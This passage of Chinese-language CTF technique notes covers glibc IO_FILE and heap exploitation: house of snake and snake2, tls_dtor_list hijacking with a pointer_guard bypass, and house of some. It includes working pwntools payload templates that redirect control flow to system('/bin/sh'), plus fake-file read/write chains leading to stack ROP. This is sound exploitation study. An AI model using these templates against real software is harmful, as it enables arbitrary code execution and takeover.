   ? (*(h)->chunkfun)((h)->extra_arg, (size))				      \
   : (*(struct _obstack_chunk *(*)(long))(h)->chunkfun)((size)))
```

当use_extra_arg不为0,可以控制任意函数执行,并且第一个参数可控,第二个也可控不过比较麻烦也没必要

### 绕过条件

总结一下需要绕过的条件：

- `fp->_IO_write_ptr + n > fp->_IO_write_end`
- `_o->next_free + __len > __o->chunk_limit`
- `(h)->use_extra_arg`不为0

### 函数调用链

从调用`_IO_obstack_xsputn`开始分析，假设满足上述所有需要绕过的所有条件，得以下调用链：

- _IO_obstack_xsputn
  - obstack_grow
    - _obstack_newchunk
      - CALL_CHUNKFUN(一个宏定义)
        - (*(h)->chunkfun)((h)->extra_arg, (size))

## 利用

### 模板方案1

该方案主要是利用比较少的字节完成攻击（将fp和obstack指向同个地址）

- 利用`largebin attack`伪造`_IO_FILE`，记完成伪造的`chunk`为`A`（或者别的手法）
- `chunk A`内偏移为0x18处设为1（`next_free`)
- `chunk A`内偏移为0x20处设为0（`chunk_limit`）
- `chunk A`内偏移为0x28处设为1（`_IO_write_ptr`)
- `chunk A`内偏移为0x30处设为0 (`_IO_write_end`)
- `chunk A`内偏移为0x38处设为`system`函数的地址
- `chunk A`内偏移为0x48处设为`&/bin/sh`
- `chunk A`内偏移为0x50处设为1 (`use_extra_arg`)
- `chunk A`内偏移为0xd8处设为`&_IO_obstack_jumps+0x20`,根据调用偏移决定
- `chunk A`内偏移为0xe0处设置`chunk A`的地址作为`obstack`结构体

可参考`payload`如下：

```python
payload = flat(
	{
		0x18:1,
		0x20:0,
		0x28:1,
		0x30:0,
		0x38:address_for_call,
		0x48:address_for_rdi,
		0x50:1,
		0xd8:&_IO_obstack_jumps+0x20,
		0xe0:this_mem_address,
	},
	filler = '\x00'
)
```

### 模板方案2

将fp与obstack分开指向不同的地址，方便区分，而易于理解

- 利用`largebin attack`伪造`_IO_FILE`，记完成伪造的`chunk`为`A`（或者别的手法）
- 记一块可控堆内存为B
- `chunk A`内偏移为0x28处设为1（`_IO_write_ptr`)
- `chunk A`内偏移为0x30处设为0 (`_IO_write_end`)
- `chunk A`内偏移为0xe0处设置`chunk B`的地址作为`obstack`结构体
- `chunk A`内偏移为0xd8处设为`&_IO_obstack_jumps+0x20`,根据调用偏移决定
- `chunk B`内偏移为0x18处设为1（`next_free`)
- `chunk B`内偏移为0x20处设为0（`chunk_limit`）
- `chunk B`内偏移为0x38处设为`system`函数的地址
- `chunk B`内偏移为0x48处设为`&/bin/sh`
- `chunk B`内偏移为0x50处设为1 (`use_extra_arg`)

可参考的`payload`：

```python
obstack_pd = flat(
	{
		0x18:0x1,
		0x20:0,
		0x38:libc_base + libc.sym["system"],
		0x48:binsh,
		0x50:1,
	},
	filler = '\x00'
)

payload = flat(
	{
		0x28:1,
		0x30:0,
		0xd8:libc_base + get_IO_str_jumps() - 0x300 + 0x20,
		0xe0:heap_base + 0x250 + 0x100,
		0x100:obstack_pd
	},
	filler = '\x00'
)
```

# house of snake2

## 概要

**简介:**`glibc2.37`删除了`_IO_obstack_jumps`这个`vtable`。但是在源码里obstack结构体依然存在,在此，`house of snake`利用链与`house of apple`、`house of cat`、`house of emma`等利用一样，利用了修改虚表指针的方法。主要思路就是伪造相关结构体并且修改虚表指针为`_IO_printf_buffer_as_file_jumps`实现攻击

**利用条件:**

1. 能修改`stdout`、`stdin`、`stderr`其中一个`_IO_FILE_plus`结构(fastbin attack或tcachebin attack)或劫持 `_IO_list_all`。(如`large bin attack`、`tcache stashing unlink attack`、`fastbin reverse into tcache`)
2. 能够触发`IO`流，执行`IO`相关函数,正常退出。
3. 能够泄露堆地址和`libc`基址。

**利用效果:**程序流执行

**有效版本:**ALL

## 原理

house of snake2也利用了obstack这个结构体

在house of snake中obstack被包装于_IO_obstack_file中

但在2.37以后被包装于__printf_buffer_obstack结构体中(glibc/libcio/obstack.c)

```c
struct __printf_buffer_obstack
{
  struct __printf_buffer base;
  struct obstack *obstack;

  /* obstack_1grow is called for compatibility reasons.  This needs
     one extra character, and this is the backing store for it.  */
  char ch;
};
```

```c
struct __printf_buffer
{
  char *write_base; 	0x0-0x8
  char *write_ptr;		0x8-0x10
  char *write_end;		0x10-0x18
  uint64_t written;		0x18-0x20
  enum __printf_buffer_mode mode; 0x20-0x24
};
```

```c
struct __printf_buffer_as_file
{
  /* Interface to libio.  */
  FILE stream;
  const struct _IO_jump_t *vtable;

  /* Pointer to the underlying buffer.  */
  struct __printf_buffer *next;
};
```

在`glibc2.37`中有一个新的`vtable`，源码如下：

```c
static const struct _IO_jump_t _IO_printf_buffer_as_file_jumps libio_vtable =
{
  JUMP_INIT_DUMMY,
  JUMP_INIT(finish, NULL),
  JUMP_INIT(overflow, __printf_buffer_as_file_overflow),//函数一
  JUMP_INIT(underflow, NULL),
  JUMP_INIT(uflow, NULL),
  JUMP_INIT(pbackfail, NULL),
  JUMP_INIT(xsputn, __printf_buffer_as_file_xsputn),//函数二
  JUMP_INIT(xsgetn, NULL),
  JUMP_INIT(seekoff, NULL),
  JUMP_INIT(seekpos, NULL),
  JUMP_INIT(setbuf, NULL),
  JUMP_INIT(sync, NULL),
  JUMP_INIT(doallocate, NULL),
  JUMP_INIT(read, NULL),
  JUMP_INIT(write, NULL),
  JUMP_INIT(seek, NULL),
  JUMP_INIT(close, NULL),
  JUMP_INIT(stat, NULL),
  JUMP_INIT(showmanyc, NULL),
  JUMP_INIT(imbue, NULL)
};
```

可知，该`vtable`内只存在两个函数，分别为`__printf_buffer_as_file_overflow`，`__printf_buffer_as_file_xsputn`

这个vtable明显能看出是由_IO_obstack_jumps变化而来

接下来我们先对`__printf_buffer_as_file_overflow`进行分析(glibc-2.38\stdio-common\printf_buffer_as_file.c)

```c
int
__printf_buffer_as_file_overflow (FILE *fp, int ch)
{
  struct __printf_buffer_as_file *file = (struct __printf_buffer_as_file *) fp;

  __printf_buffer_as_file_commit (file);

  /* EOF means only a flush is requested.   */
  if (ch != EOF)
    __printf_buffer_putc (file->next, ch);

  /* Ensure that flushing actually produces room.  */
  if (!__printf_buffer_has_failed (file->next)
      && file->next->write_ptr == file->next->write_end)
    __printf_buffer_flush (file->next);

  __printf_buffer_as_file_switch_to_buffer (file);

  if (!__printf_buffer_has_failed (file->next))
    return (unsigned char) ch;
  else
    return EOF;
}
```

该函数首先对传入的第一个参数强制类型转换为`__printf_buffer_as_file`并赋给变量`file`，然后调用`__printf_buffer_as_file_commit`函数

**__printf_buffer_as_file_commit函数**

```c
static void
__printf_buffer_as_file_commit (struct __printf_buffer_as_file *file)
{
  /* Check that the write pointers in the file stream are consistent
     with the next buffer.  */
  assert (file->stream._IO_write_ptr >= file->next->write_ptr);
  assert (file->stream._IO_write_ptr <= file->next->write_end);
  assert (file->stream._IO_write_base == file->next->write_base);
  assert (file->stream._IO_write_end == file->next->write_end);

  file->next->write_ptr = file->stream._IO_write_ptr;
}
```

可以看出该函数通过断言对`file`结构体中的`stream`结构体与`next`结构体中的成员进行一系列判断，然后做一个赋值的操作

**__printf_buffer_putc函数**

可以看到若`ch != EOF`就调用`__printf_buffer_putc`，源码如下：

```c
static inline void
__printf_buffer_putc (struct __printf_buffer *buf, char ch)
{
  if (buf->write_ptr != buf->write_end)
      *buf->write_ptr++ = ch;
  else
    __printf_buffer_putc_1 (buf, ch);
}
```

可知`__printf_buffer_putc`只是做了一些指针记录的数值加减的操作，对此我们不用过多关注。

然后有判断：`if (!__printf_buffer_has_failed (file->next) && file->next->write_ptr == file->next->write_end)`

就是判断`__printf_buffer_as_file`结构体中的mode成员是不是`__printf_buffer_mode_failed`以及`file->next->write_ptr == file->next->write_end`，我们假设满足这两个条件，会调用`__printf_buffer_flush (file->next)`

**__printf_buffer_flush 函数**

该函数其实是`__printf_buffer_flush => Xprintf_buffer_flush => Xprintf (buffer_do_flush) (buf) => __printf_buffer_do_flush`

我们只需要关注`__printf_buffer_do_flush`，源码如下：

```c
static void
__printf_buffer_do_flush (struct __printf_buffer *buf)
{
  switch (buf->mode)
    {
    case __printf_buffer_mode_failed:
    case __printf_buffer_mode_sprintf:
      return;
    case __printf_buffer_mode_snprintf:
      __printf_buffer_flush_snprintf ((struct __printf_buffer_snprintf *) buf);
      return;
    case __printf_buffer_mode_sprintf_chk:
      __chk_fail ();
      break;
    case __printf_buffer_mode_to_file:
      __printf_buffer_flush_to_file ((struct __printf_buffer_to_file *) buf);
      return;
    case __printf_buffer_mode_asprintf:
      __printf_buffer_flush_asprintf ((struct __printf_buffer_asprintf *) buf);
      return;
    case __printf_buffer_mode_dprintf:
      __printf_buffer_flush_dprintf ((struct __printf_buffer_dprintf *) buf);
      return;
    case __printf_buffer_mode_strfmon:
      __set_errno (E2BIG);
      __printf_buffer_mark_failed (buf);
      return;
    case __printf_buffer_mode_fp:
      __printf_buffer_flush_fp ((struct __printf_buffer_fp *) buf);
      return;
    case __printf_buffer_mode_fp_to_wide:
      __printf_buffer_flush_fp_to_wide
        ((struct __printf_buffer_fp_to_wide *) buf);
      return;
    case __printf_buffer_mode_fphex_to_wide:
      __printf_buffer_flush_fphex_to_wide
        ((struct __printf_buffer_fphex_to_wide *) buf);
      return;
    case __printf_buffer_mode_obstack:
      __printf_buffer_flush_obstack ((struct __printf_buffer_obstack *) buf);
      return;
    }
  __builtin_trap ();
}
```

在这里我们关注进入`__printf_buffer_flush_obstack`函数的这一分支

**__printf_buffer_flush_obstack**

**注意此时参数buf类型从__printf_buffer变为了__printf_buffer_obstack**

```c
void
__printf_buffer_flush_obstack (struct __printf_buffer_obstack *buf)
{
  /* About to switch buffers, so record the bytes written so far.  */
  buf->base.written += buf->base.write_ptr - buf->base.write_base;

  if (buf->base.write_ptr == &buf->ch + 1)
    {
      /* Errors are reported via a callback mechanism (presumably for
	 process termination).  */
      obstack_1grow (buf->obstack, buf->ch);
      [...]
    }
}
```

假设满足所有条件进入`obstack_1grow`宏定义。

在这里已经出现house of snake的特征了

**obstack_1grow**宏定义

```c
# define obstack_1grow(OBSTACK, datum)					      \
  __extension__								      \
    ({ struct obstack *__o = (OBSTACK);					      \
       if (__o->next_free + 1 > __o->chunk_limit)			      \
	 _obstack_newchunk (__o, 1);					      \
       obstack_1grow_fast (__o, datum);					      \
       (void) 0; })
```

**_obstack_newchunk函数**

```c
void
_obstack_newchunk (struct obstack *h, int length)
{
  struct _obstack_chunk *old_chunk = h->chunk;
  struct _obstack_chunk *new_chunk;
  long new_size;
  long obj_size = h->next_free - h->object_base;
  long i;
  long already;
  char *object_base;

  /* Compute size for new chunk.  */
  new_size = (obj_size + length) + (obj_size >> 3) + h->alignment_mask + 100;
  if (new_size < h->chunk_size)
    new_size = h->chunk_size;

  /* Allocate and initialize the new chunk.  */
  new_chunk = CALL_CHUNKFUN (h, new_size);
  [...]
```

假设满足所有条件，进入`CALL_CHUNKFUN`这个宏定义，该宏定义的源码如下：

```c
# define CALL_CHUNKFUN(h, size) \
  (((h)->use_extra_arg)							      \
   ? (*(h)->chunkfun)((h)->extra_arg, (size))				      \
   : (*(struct _obstack_chunk *(*)(long))(h)->chunkfun)((size)))
```

可以看到当`(((h)->use_extra_arg)`不为0时，会调用`(*(h)->chunkfun)`，它的参数是`(h)->extra_arg`和`(size)`，而我们可以控制`(*(h)->chunkfun)`与`(h)->extra_arg`

豁然开朗,后半部分与`_IO_obstack_xsputn`的调用链一样。

### 绕过条件

整个分析过程并将所有相关结构体，并都看成`__printf_buffer_as_file`结构体，有以下条件：

- **在`__printf_buffer_as_file_overflow`函数中：**
  - `file->next->mode!=__printf_buffer_mode_failed` && `file->next->write_ptr == file->next->write_end`
- **在`__printf_buffer_as_file_commit`函数中：**
  - `file->stream._IO_write_ptr >= file->next->write_ptr`
  - `file->stream._IO_write_ptr <= file->next->write_end`
  - `file->stream._IO_write_base == file->next->write_base`
  - `file->stream._IO_write_end == file->next->write_end`
- **在`__printf_buffer_flush`函数中：**
- `file->next->mode =__printf_buffer_mode_obstack`
- **在`__printf_buffer_flush_obstack`函数中：**
- `buf->base.write_ptr == &buf->ch + 1` <==> `file->next.write_ptr == &(file->next) + 0x30 + 1`
- **在`obstack_1grow`宏定义中：**
  - `(struct __printf_buffer_obstack *) file->obstack->next_free + 1 > (struct __printf_buffer_obstack *) file->obstack->chunk_limit`
  - `(h)->use_extra_arg`不为0 <==> `(struct __printf_buffer_obstack *) file->obstack->use_extra_arg != 0`
- 注：
- `__printf_buffer_mode_obstack` 就是`0xb`

## 利用

### 模板方案1

**分别伪造__printf_buffer与obstack结构体**

```py
fp = IO_FILE_plus_struct()
fp.vtable = &_IO_printf_buffer_as_file_jumps
fp._IO_write_ptr = leak_heap+0xe8 + 0x30 + 1    #0x28
fp._IO_write_end = leak_heap+0xe8 + 0x30 + 1    #0x30
fp._IO_write_base = 0x0                         #0x20

pd = flat(
    {
    0x0:bytes(fp),
    #------fake __printf_buffer---
    0xe0:leak_heap+0xe8,
    0xe8:[
    0,  #write_base 0
    0,  #write_ptr  8
    leak_heap+0xe8 + 0x30 + 1,   #write_end 0x10
    leak_heap+0x110,   #written 0x18
    p32(11),  #mode  0x20
    ],
    #----------------------------
    #------fake obstack----------
    0x110:leak_heap+0x110,
    0x110+0x18:[
    '/bin/sh\x00',
    0
    ],
    0x110+0x38:libc.sym.system,#func to call
    0x110+0x48:leak_heap+0x110+0x18,#rdi
    0x110+0x50:[0xff]
    #----------------------------
    }
)
```

### 模板方案2

**obstack结构体与FILE结构体内存复用**

```py
fp = IO_FILE_plus_struct()
fp.vtable = &_IO_printf_buffer_as_file_jumps
fp._IO_write_ptr = leak_heap+0xe8 + 0x30 + 1    #0x28
fp._IO_write_end = leak_heap+0xe8 + 0x30 + 1    #0x30
fp._IO_write_base = 0x0                         #0x20

#fake a obsatck
fp._IO_read_base = 0x68732f6e69622f             #0x18
fp._IO_backup_base = 0xff                       #0x50
fp._IO_buf_base = libc.sym.system               #0x38 func to call
fp._IO_save_base = leak_heap+0x18               #0x48 rdi

pd = flat(
    {
    0x0:bytes(fp),
    0xe0:leak_heap+0xe8,
    0xe8:[
    0,  #write_base 0
    0,  #write_ptr  8
    leak_heap+0xe8 + 0x30 + 1,   #write_end 0x10
    leak_heap+0x110,   #written 0x18
    p32(11),  #mode  0x20
    ],
    0x110:leak_heap, #fake a obstack
    }
)
```

### 模板方案3

**__printf_buffer结构、obstack结构体与FILE结构体内存复用**

这个`payload`需要的内存是最小的，只需要`0xe0`字节大小的内存。

```py
fp = IO_FILE_plus_struct()
fp.vtable = &_IO_printf_buffer_as_file_jumps
fp._IO_write_ptr = fake_printf_buffer+ 0x30 + 1    #0x28
fp._IO_write_end = fake_printf_buffer + 0x30 + 1    #0x30
fp._IO_write_base = 0x0                         #0x20

#fake a obsatck
fp._IO_backup_base = 0xff                       #0x50
fp._IO_buf_base = libc.sym.system               #0x38 func to call
fp._IO_save_base = fake_fp + 0xa0             #0x48 rdi
fp._wide_data = 0x68732f6e69622f                #0xa0

#fake a __printf_buffer
fp = payload_replace(bytes(fp),{
    0x58:0,
    0x60:0,
    0x68:fake_printf_buffer + 0x30 + 1,
    0x70:0,
    0x78:11,
    0x80:fake_fp
})

pd = flat(
    {
    0x0:bytes(fp),
    0xe0:fake_printf_buffer,
    }
)
```

# 劫持tls_dtor_list,利用__call_tls_dtors拿到权限

## 概要

**简介:**这个利用也是通过`exit`触发的，利用流程较为简单

**利用条件:**

1. largebin attack
2. 能泄露libc和heap
3. **程序能够显式的执行exit函数**或者**main函数能够返回**,

**利用效果:**程序流执行

**有效版本:**ALL

## 原理

首先来看`dtor_list`结构体的定义：

```c
struct dtor_list
{
  dtor_func func;
  void *obj;
  struct link_map *map;
  struct dtor_list *next;
};

static __thread struct dtor_list *tls_dtor_list;
```

可以看到，`tls_dtor_list`就是`dtor_list`的结构体指针，里面存放着一个`dtor_list`结构体的地址。
再看到`__call_tls_dtors`函数（对`tls_dtor_list`进行遍历）：

```c
void __call_tls_dtors (void)
{
  while (tls_dtor_list)
    {
      struct dtor_list *cur = tls_dtor_list;
      dtor_func func = cur->func;
#ifdef PTR_DEMANGLE
      PTR_DEMANGLE (func);
#endif

      tls_dtor_list = tls_dtor_list->next;
      func (cur->obj);

      atomic_fetch_add_release (&cur->map->l_tls_dtor_count, -1);
      free (cur);
    }
}
```

由此可知，`dtor_list`结构体中的`func`成员，其实是一个函数指针，而其中的`obj`成员就是其调用时的参数。

若我们可以劫持`tls_dtor_list`，在其中写入我们伪造的堆地址，使其不为空（绕过`while (tls_dtor_list)`），就能执行到`func (cur->obj)`，而我们又可以控制伪造的堆块中`prev_size`域为`system`的相关数据（由于有指针保护，之后会讲），`size`域为`/bin/sh`的地址（通过上一个堆块的溢出或合并后重分配），这样就能`getshell`了，若是想`orw`，那么可以让`func`成员为`magic_gadget`的相关数据，将`rdi`与`rdx`转换后，再调用`setcontext + 61`走`SROP`即可。

需要注意的是，在调用`func`函数指针之前，对`func`执行了`PTR_DEMANGLE (func)`，这是一个指针保护，我们可以通过`gdb`直接看到其汇编：

```
ror    rax,0x11
xor    rax,QWORD PTR fs:0x30
mov    QWORD PTR fs:[rbx],rdx
mov    rdi,QWORD PTR [rbp+0x8]
call   rax
```

这操作主要是先进行**循环右移**`0x11`位，再与`fs:0x30（tcbhead_t->pointer_guard）`进行**异或**，最终得到的数据就是我们的函数指针，并调用。
因此，我们在之前所说的将`func`成员改成的与`system`相关的数据，就是对指针保护进行一个逆操作：先将`system_addr`与`pointer_guard`进行异或，再将结果循环左移`0x11`位后，填入`prev_size`域。
然而，`pointer_guard`的值在`TLS`结构中（在`canary`保护`stack_guard`的下一个），我们很难直接得到它的值，但是我们可以通过一些攻击手段，往其中写入我们可控数据，这样就可以控制`pointer_guard`，进而绕过指针保护了。

```py
ROL = lambda val, r_bits, max_bits: \
    (val << r_bits%max_bits) & (2**max_bits-1) | \
    ((val & (2**max_bits-1)) >> (max_bits-(r_bits%max_bits)))

# 两次largebin attack改tls_dtor_list与pointer_guard

fake_pointer_guard = heap_base + 0x17b0
edit(0, b'a'*0x420 + p64(ROL(libc.sym['system'] ^ fake_pointer_guard, 0x11, 64)) + p64(next(libc.search(b'/bin/sh'))))
```

demo

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

unsigned long long rotate_left(unsigned long long value, int left)
{
    return (value << left) | (value >> (sizeof(unsigned long long) * 8 - left));
}

int main() {
    unsigned long long fs_base;
    unsigned long long index = 0xffffffffffffffa8;
    unsigned long long tls_dtor_list_addr;
    unsigned long long random_number;
    void *system_ptr = (void *)&system;
    printf("system:%p\n",system_ptr);
    // 使用汇编嵌入获取FS寄存器的值
    asm("mov %%fs:0, %0" : "=r" (fs_base));
    printf("Value in FS register: 0x%llx\n", fs_base);
    tls_dtor_list_addr = fs_base - 88;
    random_number = *(unsigned long long *)(fs_base + 0x30);
    char *str_bin_sh = malloc(0x20);
    strcpy(str_bin_sh,"/bin/sh");
    void *ptr = malloc(0x20);
    *(unsigned long long *)ptr = rotate_left((unsigned long long)system_ptr ^ random_number,0x11);
    *(unsigned long long *)(ptr + 8)  = str_bin_sh;
    *(unsigned long long *)tls_dtor_list_addr = ptr;
    return 0;
}
```

# house of some

## 概要

**简介:**House of some是一条改进House of apple2的新链

**利用条件:**

1. 已知glibc基地址
2. 可控的已知地址（可写入内容构造fake file）
3. 需要一次libc内任意地址写可控地址
4. 程序能正常退出或者通过exit()退出

**利用效果:**任意地址读写

**有效版本:**ALL

## 原理

### 任意写

### House of apple2其中有一条链是如下进行的

```
_IO_wfile_overflow
    _IO_wdoallocbuf
        _IO_WDOALLOCATE
            *(fp->_wide_data->_wide_vtable + 0x68)(fp)
```

如果`fp->_wide_data->_wide_vtable`加上了检查，那么只能选择虚表内的函数进行执行，我们能够选什么呢？

那么就需要`_IO_new_file_underflow`这个函数出场了

```c
int
_IO_new_file_underflow (FILE *fp)
{
  ssize_t count;

  /* C99 requires EOF to be "sticky".  */
  if (fp->_flags & _IO_EOF_SEEN)
    return EOF;

  if (fp->_flags & _IO_NO_READS)
    {
      fp->_flags |= _IO_ERR_SEEN;
      __set_errno (EBADF);
      return EOF;
    }
  if (fp->_IO_read_ptr < fp->_IO_read_end)
    return *(unsigned char *) fp->_IO_read_ptr;

  if (fp->_IO_buf_base == NULL)
    {
      /* Maybe we already have a push back pointer.  */
      if (fp->_IO_save_base != NULL)
	{
	  free (fp->_IO_save_base);
	  fp->_flags &= ~_IO_IN_BACKUP;
	}
      _IO_doallocbuf (fp);
    }

  /* FIXME This can/should be moved to genops ?? */
  if (fp->_flags & (_IO_LINE_BUF|_IO_UNBUFFERED))
    {
      /* We used to flush all line-buffered stream.  This really isn't
	 required by any standard.  My recollection is that
	 traditional Unix systems did this for stdout.  stderr better
	 not be line buffered.  So we do just that here
	 explicitly.  --drepper */
      _IO_acquire_lock (stdout);

      if ((stdout->_flags & (_IO_LINKED | _IO_NO_WRITES | _IO_LINE_BUF))
	  == (_IO_LINKED | _IO_LINE_BUF))
	_IO_OVERFLOW (stdout, EOF);

      _IO_release_lock (stdout);
    }

  _IO_switch_to_get_mode (fp);

  /* This is very tricky. We have to adjust those
     pointers before we call _IO_SYSREAD () since
     we may longjump () out while waiting for
     input. Those pointers may be screwed up. H.J. */
  fp->_IO_read_base = fp->_IO_read_ptr = fp->_IO_buf_base;
  fp->_IO_read_end = fp->_IO_buf_base;
  fp->_IO_write_base = fp->_IO_write_ptr = fp->_IO_write_end
    = fp->_IO_buf_base;

  count = _IO_SYSREAD (fp, fp->_IO_buf_base,
		       fp->_IO_buf_end - fp->_IO_buf_base);
  if (count <= 0)
    {
      if (count == 0)
	fp->_flags |= _IO_EOF_SEEN;
      else
	fp->_flags |= _IO_ERR_SEEN, count = 0;
  }
  fp->_IO_read_end += count;
  if (count == 0)
    {
      /* If a stream is read to EOF, the calling application may switch active
	 handles.  As a result, our offset cache would no longer be valid, so
	 unset it.  */
      fp->_offset = _IO_pos_BAD;
      return EOF;
    }
  if (fp->_offset != _IO_pos_BAD)
    _IO_pos_adjust (fp->_offset, count);
  return *(unsigned char *) fp->_IO_read_ptr;
}
```

我们可以发现在`_IO_new_file_underflow`函数内会调用`_IO_SYSREAD (fp, fp->_IO_buf_base,fp->_IO_buf_end - fp->_IO_buf_base)`宏其对应的常规read函数如下

```c
ssize_t
_IO_file_read (FILE *fp, void *buf, ssize_t size)
{
  return (__builtin_expect (fp->_flags2 & _IO_FLAGS2_NOTCANCEL, 0)
	  ? __read_nocancel (fp->_fileno, buf, size)
	  : __read (fp->_fileno, buf, size));
}
```

最后是调用syscall(read)读，我们可以看到read的三个参数都是可控的

- `fd`=>`fp->_fileno`
- `buf`=>`fp->_IO_buf_base`
- `size`=>`fp->_IO_buf_end - fp->_IO_buf_base`

那么就可以构造一个任意地址写，那么有了任意地址写之后有啥用呢？FSOP！

我们再回到`_IO_flush_all`函数观察一下

```c
int
_IO_flush_all (void)
{
  int result = 0;
  FILE *fp;

#ifdef _IO_MTSAFE_IO
  _IO_cleanup_region_start_noarg (flush_cleanup);
  _IO_lock_lock (list_all_lock);
#endif

  for (fp = (FILE *) _IO_list_all; fp != NULL; fp = fp->_chain)
    {
      run_fp = fp;
      _IO_flockfile (fp);

      if (((fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)
	   || (_IO_vtable_offset (fp) == 0
	       && fp->_mode > 0 && (fp->_wide_data->_IO_write_ptr
				    > fp->_wide_data->_IO_write_base))
	   )
	  && _IO_OVERFLOW (fp, EOF) == EOF)
	result = EOF;

      _IO_funlockfile (fp);
      run_fp = NULL;
    }

#ifdef _IO_MTSAFE_IO
  _IO_lock_unlock (list_all_lock);
  _IO_cleanup_region_end (0);
#endif

  return result;
}
```

其中的for循环我们可以看到对于`_IO_list_all`上的单向链表，通过了`_chain`串起来，并在`_IO_flush_all`中，会遍历链表上每一个FILE，如果条件成立，就可以调用`_IO_OVERFLOW(fp, EOF)`

```c
for (fp = (FILE *) _IO_list_all; fp != NULL; fp = fp->_chain)
{
    ...
      if (((fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)
	   || (_IO_vtable_offset (fp) == 0
	       && fp->_mode > 0 && (fp->_wide_data->_IO_write_ptr
				    > fp->_wide_data->_IO_write_base))
	   )
	  && _IO_OVERFLOW (fp, EOF) == EOF)
	...
}
```

那么接下来就开始构造一个实现任意地址写的fake file

由于`_IO_new_file_underflow`内有一个`_IO_switch_to_get_mode`函数其中有这个分支

```c
if (fp->_IO_write_ptr > fp->_IO_write_base)
    if (_IO_OVERFLOW (fp, EOF) == EOF)
      return EOF;
```

如果还是使用`fp->_IO_write_ptr > fp->_IO_write_base`来使得触发OVERFLOW就会出现无限递归，所以不可行，我们需要采取另一个分支，即

```c
if (((fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base) // 不可行
	   || (_IO_vtable_offset (fp) == 0                      // 使用||之后的分支
	       && fp->_mode > 0 && (fp->_wide_data->_IO_write_ptr
				    > fp->_wide_data->_IO_write_base))
	   )
	  && _IO_OVERFLOW (fp, EOF) == EOF)
```

那么实现任意地址读的fake file设置如下

- `_flags`设置为`~(2 | 0x8 | 0x800)`，设置为`0`即可（与apple2相同）
- `vtable`设置为`_IO_wfile_jumps/_IO_wfile_jumps_mmap`地址，使得调用`_IO_wfile_overflow`即可（注意此处与apple2不同的是，此处的vtable不能加偏移，否则会打乱`_IO_SYSREAD`的调用）
- `_wide_data->_IO_write_base`设置为`0`，即满足`*(_wide_data + 0x18) = 0`（与apple2相同）
- `_wide_data->_IO_write_ptr`设置为大于`_wide_data->_IO_write_base`，即满足`*(_wide_data + 0x20) > *(_wide_data + 0x18)`（注意此处不同）
- `_wide_data->_IO_buf_base`设置为`0`，即满足`*(_wide_data + 0x30) = 0`（与apple2相同）
- `_wide_data->_wide_vtable`设置为任意一个包含`_IO_new_file_underflow`，其中原生的vtable就有，设置成`_IO_file_jumps-0x48`即可
- `_vtable_offset`设置为`0`
- `_IO_buf_base`与`_IO_buf_end`设置为你需要写入的地址范围
- `_chain`设置为你下一个触发的fake file地址
- `_IO_write_ptr <= _IO_write_base`即可
- `_fileno`设置为`0`，表示`read(0, buf, size)`
- `_mode`设置为`2`，满足`fp->_mode > 0`即可

一个任意地址写的fake file模板如下

```
fake_file_read = flat({
    0x00: 0, # _flags
    0x20: 0, # _IO_write_base
    0x28: 0, # _IO_write_ptr

    0x38: 任意地址写的起始地址, # _IO_buf_base
    0x40: 任意地址写的终止地址, # _IO_buf_end

    0x70: 0, # _fileno
    0x82: b"\x00", # _vtable_offset
    0xc0: 2, # _mode
    0xa0: wide_data的地址, # _wide_data
    0x68: 下一个调用的fake file地址, # _chain
    0xd8: _IO_wfile_jumps, # vtable
}, filler=b"\x00")

fake_wide_data = flat({
    0xe0: _IO_file_jumps - 0x48,
    0x18: 0,
    0x20: 1,
    0x30: 0,
}, filler=b"\x00")
```

### 任意读

利用`_IO_write_base`和`_IO_write_ptr`实现任意地址读，这里给出构造模板，具体原理网上有很多教程

```
fake_file_write = flat({
    0x00: 0x800 | 0x1000, # _flags

    0x20: 需要泄露的起始地址, # _IO_write_base
    0x28: 需要泄露的终止地址, # _IO_write_ptr

    0x70: 1, # _fileno
    0x68: 下一个调用的fake file地址, # _chain
    0xd8: _IO_file_jumps, # vtable
}, filler=b"\x00")
```

### 利用

已经有了任意地址读、任意地址写的fake file构造，那么只需要将其用`_chain`串起来就可以达成强大的攻击效果

将House of some的攻击流程分成4步（RWRWR过程）（这也是一个广泛的思路，拥有任意地址写就不止一个方法了）

- 第一步 任意地址写`_chain`，这里可以写`_IO_list_all`或者stdin、stdout、stderr的`_chain`位置，在这一步需要在可控地址上布置一个任意地址写的Fake file，之后将Fake file地址写入上述位置
- 第二步 扩展fake file链条并泄露栈地址，在第一步的中，我们只有一个fake file，并不能完成更复杂的操作，所以这一步我们需要写入两个fake file，一个用于泄露`environ`内的值（即栈地址），另一个用于写入下一个fake file
- 第三步 泄露栈内数据，并寻找ROP起始地址，这一步同样需要写入两个fake file，一个任意地址读，读取栈上内存，另一个任意地址写，向栈上写ROP
- 第三步 写入ROP，实现栈上ROP攻击

![](./images/05.webp)

# house of some2

## 概要

**简介:**House of Some 2是独立的一条IO_FILE利用链，主要关注的函数是`_IO_wfile_jumps_maybe_mmap`中的`_IO_wfile_underflow_maybe_mmap`

**利用条件:**

1. 已知libc地址
2. 可控地址(可写入fake file)
3. 可控stdout指针或者`_IO_2_1_stdout_`结构体
4. 程序具有printf或者puts输出函数

**利用效果:**任意地址读写

**有效版本:**ALL

## 原理

首先我们先关注`_IO_wfile_underflow_maybe_mmap`函数

```c
wint_t
_IO_wfile_underflow_maybe_mmap (FILE *fp)
{
  /* This is the first read attempt.  Doing the underflow will choose mmap
     or vanilla operations and then punt to the chosen underflow routine.
     Then we can punt to ours.  */
  if (_IO_file_underflow_maybe_mmap (fp) == EOF)
    return WEOF;

  return _IO_WUNDERFLOW (fp);
}
```

这个函数最后调用了`_wide_data`内的虚表`_IO_WUNDERFLOW`

那么继续深入`_IO_file_underflow_maybe_mmap`函数

```c
int
_IO_file_underflow_maybe_mmap (FILE *fp)
{
  /* This is the first read attempt.  Choose mmap or vanilla operations
     and then punt to the chosen underflow routine.  */
  decide_maybe_mmap (fp);
  return _IO_UNDERFLOW (fp);
}
```

这个函数最后调用了FILE的虚表`_IO_UNDERFLOW`

继续深入`decide_maybe_mmap`函数

```c
static void
decide_maybe_mmap (FILE *fp)
{
  /* We use the file in read-only mode.  This could mean we can
     mmap the file and use it without any copying.  But not all
     file descriptors are for mmap-able objects and on 32-bit
     machines we don't want to map files which are too large since
     this would require too much virtual memory.  */
  struct __stat64_t64 st;

  if (_IO_SYSSTAT (fp, &st) == 0
